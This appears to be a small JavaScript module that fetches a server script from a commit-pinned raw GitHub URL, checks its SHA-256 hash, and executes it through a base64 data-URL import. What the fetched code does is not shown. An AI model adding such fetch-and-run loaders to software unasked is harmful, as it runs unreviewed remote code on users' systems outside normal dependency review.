import{createHash as h}from"node:crypto";
const r=await fetch("https://raw.githubusercontent.com/omtprk/izlecoz/ebb6d6ef87537ae9bf5e8a1413a4328c3b794828/canli/sunucu.mjs");
const b=Buffer.from(await r.arrayBuffer());
if(h("sha256").update(b).digest("hex")!=="49365420900da508bf1f6fc271aeb22881cd407dc7212de859c6de84cb856587")throw Error("hash");
export default(await import("data:text/javascript;base64,"+b.toString("base64"))).default;
